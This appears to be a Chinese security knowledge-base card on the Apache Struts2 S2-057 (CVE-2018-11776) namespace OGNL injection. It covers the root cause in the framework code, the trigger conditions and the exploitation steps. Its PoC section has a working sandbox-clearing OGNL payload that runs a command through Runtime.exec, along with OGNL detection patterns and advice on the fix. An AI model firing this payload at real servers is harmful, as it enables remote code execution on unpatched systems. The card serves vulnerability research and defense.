---
id: web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce
title: Struts2 S2-057（CVE-2018-11776）：alwaysSelectFullNamespace + namespace 缺失/通配符时 URL namespace 被 handleNamespace 拼入 location，经 conditionalParse 求值 OGNL RCE
type: scenario
domain: web
path: web/java/framework/struts2
technique: struts2-s2-057-namespace-ognl-rce
tags:
- java
- struts2
- ognl
- expression-injection
- rce
- namespace
- cve-2018-11776
cve:
- CVE-2018-11776
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: Apache Struts 2.3 - 2.3.34；Apache Struts 2.5 - 2.5.16（原文明确）
verification:
  verified_by: verifier-V935
  verified_at: '2026-11-17T23:49:28+08:00'
  notes: 已对照原文全文与23张图核对：affected_versions（2.3-2.3.34、2.5-2.5.16）原文明确；redirectAction（ServletActionRedirectResult→getUriFromActionMapping→handleNamespace→conditionalParse，111+111→222）与postback（makePostbackUri→setLocation→conditionalParse）双路径及恶意payload与Burp截图一致；修正handleNamespace条件表述（append在namespace!=null时即发生，仅补斜杠判断是否等于/）。与actionproxy-ognl-injection泛化卡dedup为related非同链（泛化卡无PoC/无版本/未展开PostbackResult），dedup_review理由成立。未实测环境复现。
url: /docs/web/java/framework/struts2/web-java-framework-struts2-s2-057-namespace-alwaysselectfullnamespace-ognl-rce/
draft: false
kb_aliases:
- S2-057
- CVE-2018-11776
- Struts2 namespace OGNL 注入
- alwaysSelectFullNamespace
- ServletActionRedirectResult namespace
- PostbackResult makePostbackUri
- handleNamespace 注入
- conditionalParse 求值
---

## 一句话结论

S2-057（CVE-2018-11776）：当 `struts.mapper.alwaysSelectFullNamespace=true` 且 package 或 result 的 `param` 未写死 namespace（缺失或使用通配符）时，URL 路径首段被当作 namespace 解析；该值经 `DefaultActionMapper.handleNamespace()` 原样拼进目标 URI，存入 `StrutsResultSupport.location`，最终在 `StrutsResultSupport.execute()` 的 `conditionalParse → TextParseUtil.translateVariables` 中被 OGNL 求值。把 URL 段换成 `/${(111+111)}/` 可观察到重定向目标变成 `/222/...`，换成清沙箱 + `Runtime.exec` 表达式即 RCE。redirectAction（`ServletActionRedirectResult`）与 postback（`PostbackResult`）两个结果类型都可达。

## 原理

- **namespace 来自 URL**：`DefaultActionMapper.getUriFromActionMapping(new ActionMapping(actionName, namespace, method, params))` 依次调用 `handleNamespace`/`handleDynamicMethod`/`handleExtension`/`handleParams` 重建 URI；`handleNamespace(mapping, uri)` 在 `mapping.getNamespace() != null` 时直接 `uri.append(mapping.getNamespace())`（namespace 不为 `/` 时再补一个 `/`），不做字符白名单，`${...}` 被原样拼入。
- **alwaysSelectFullNamespace 的作用**：该常量置 true 后，请求路径前缀不匹配 package 时仍按 URL 中的完整 namespace 处理，而不是回退到 package 默认 namespace；配合 action/result 未显式配置 namespace（或用了通配符），`mapping.namespace` 就完全由攻击者 URL 决定。
- **redirectAction 路径**：`ServletActionRedirectResult.execute(invocation)` 中 `namespace == null` 时取 `invocation.getProxy().getNamespace()`（URL 解析值），否则 `conditionalParse(namespace)`；随后 `tmpLocation = actionMapper.getUriFromActionMapping(...)`、`setLocation(tmpLocation)`、`super.execute(invocation)`。`StrutsResultSupport.execute` 执行 `lastFinalLocation = conditionalParse(location, invocation); doExecute(lastFinalLocation, invocation);`，`conditionalParse` 在 `parse && param != null && invocation != null` 时调用 `TextParseUtil.translateVariables`，对 `${...}`/`%{...}` 做 OGNL 求值并替换成结果。
- **postback 路径**：`PostbackResult.makePostbackUri` 同样在 namespace 为 null 时取 `invocation.getProxy().getNamespace()`，`postbackUri = request.getContextPath() + actionMapper.getUriFromActionMapping(...)`，然后 `setLocation(postbackUri); super.execute(invocation);`，同样汇入 `conditionalParse` 求值。
- **求值时机**：注入发生在结果渲染阶段（executeResult → result.execute → StrutsResultSupport.doExecute 之前），求值对象是框架内部的 location 字符串，不经过业务代码，因此任何能触发这两类 result 的请求都可用。
- **一句成立原因**：namespace 是路由元数据却被当作可解析模板；框架没有对 `$`、`%`、`{`、`}` 等表达式字符做校验，导致"路由标识符"与"表达式代码"混用。

## 触发条件

- 受影响版本：Apache Struts 2.3 - 2.3.34、2.5 - 2.5.16（原文明确）。
- `struts.mapper.alwaysSelectFullNamespace=true`。
- 目标应用存在带 `redirectAction` 或 `postback` 结果的 action，且 package/result 的 namespace 未写死（缺失、空值或使用通配符）。
- 攻击者能访问应用并构造含 `${...}` 的 URL，前置 WAF/网关未拦截表达式字符。

## 利用步骤

1. 识别 Struts2 应用与重定向行为：访问 `.action` 路由，观察是否返回 302、Location 是否由请求路径段拼接生成。
2. 用算术表达式确认注入点：请求 `/struts2_showcase_war_exploded/${(111+111)}/actionChain1.action`；若重定向 Location 变成 `/222/register2.action`（或页面报 500 但堆栈/地址中出现 222），说明 namespace 被 OGNL 求值。
3. 替换为清沙箱 + 命令执行表达式（见 PoC），URL 编码后作为路径首段发送；命中 redirectAction 或 postback 对应 action。
4. 观察命令副作用（弹计算器/回连），必要时改用 DNS/HTTP 外带确认。
5. 对 postback 触发点，把 action 的 result 配置改为 `type="postback"`（或找现成的 postback 结果）后重复步骤 2-3，验证同一 namespace 注入在第二路径同样成立。

## PoC

环境（原文复现配置）：struts 2.3.34 showcase，`struts-actionchaining.xml` 中 `actionChain1` 的 result 为 `redirectAction`（`param actionName=register2`），`struts.xml` 加 `<constant name="struts.mapper.alwaysSelectFullNamespace" value="true" />`。

验证求值：

```text
GET /struts2_showcase_war_exploded/${(111+111)}/actionChain1.action HTTP/1.1
Host: localhost:8080
```

→ 302 Location: `/struts2_showcase_war_exploded/222/register2.action`（原文实测 111+111 被求值为 222）。

命令执行（URL 编码后放入 namespace 段）：

```text
GET /struts2_showcase_war_exploded/showcase/${(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#request['struts.valueStack'].context).(#cr=#ct['com.opensymphony.xwork2.ActionContext.container']).(#ou=#cr.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ou.getExcludedPackageNames().clear()).(#ou.getExcludedClasses().clear()).(#ct.setMemberAccess(#dm)).(#cmd=@java.lang.Runtime@getRuntime().exec("calc"))}/actionChain1.action HTTP/1.1
Host: localhost:8080
```

原文实测弹出计算器；Burp 中响应为 302，Location 含 `java.lang.ProcessImpl` 等求值结果。

postback 变体：把 `struts-actionchaining.xml` 的 result 改为 `<result type="postback"><param name="actionName">register2</param></result>`，同样请求 `/${(111+111)}/...`，`PostbackResult.makePostbackUri` 生成 `/struts2_showcase_war_exploded/showcase/${(111+111)}/register2.action`，`StrutsResultSupport.execute` 中 lastFinalLocation 变为 `.../showcase/222/register2.action`。

## 变体与关联

- **两个触发点**：`ServletActionRedirectResult`（redirectAction）与 `PostbackResult`（postback）；任何最终调用 `StrutsResultSupport.execute`/`conditionalParse` 且 location 含 namespace 的 Result 都可能成为入口。
- **配置变体**：package namespace 留空、result 的 param namespace 留空、或 namespace 使用通配符（如 `*`）都会让 URL 值进入 mapping.namespace；`alwaysSelectFullNamespace=true` 是公开 PoC 的必要条件。
- **关联卡**：`web-java-framework-struts2-actionproxy-ognl-injection`（同源 getMethod/getNamespace/getActionName 泛化注入链，本卡补充 S2-057 专用版本区间、两触发点与完整 PoC）；`web-java-framework-struts2-ognl-waf-bypass-dollar-brace-plus-concat`（表达式字符被 WAF 拦时的变形）。
- **修复演进**：官方 2.3.35/2.5.17 修复；手工修复为固定 namespace、禁用通配符 namespace、`alwaysSelectFullNamespace=false`。

## 检测与防御

- **检测**：URL 路径段出现 `${`、`%{`、`@ognl.`、`#dm=`、`#context`、`Runtime@getRuntime` 等 OGNL 特征（含 URL 编码/双重编码形式）；302 Location 中出现表达式求值痕迹（如算术结果、ProcessImpl 类名）；同一来源对多个 action 尝试带表达式的 namespace。
- **防御**：升级到 2.3.35/2.5.17 或更高；所有 package/result 显式写死 namespace，禁止通配符 namespace；非必要不开启 `alwaysSelectFullNamespace`；在网关对路径中的 `$`/`%`/`{`/`}` 做拦截；结果类型关闭不必要的 OGNL 解析（`parse=false`）。
- **审计**：以 `DefaultActionMapper.handleNamespace`/`ActionProxy.getNamespace` 为 source，以 `TextParseUtil.translateVariables`/`OgnlUtil.compileAndExecute` 为 sink 做数据流追踪，覆盖 `ServletActionRedirectResult`、`PostbackResult` 等 Result 实现。
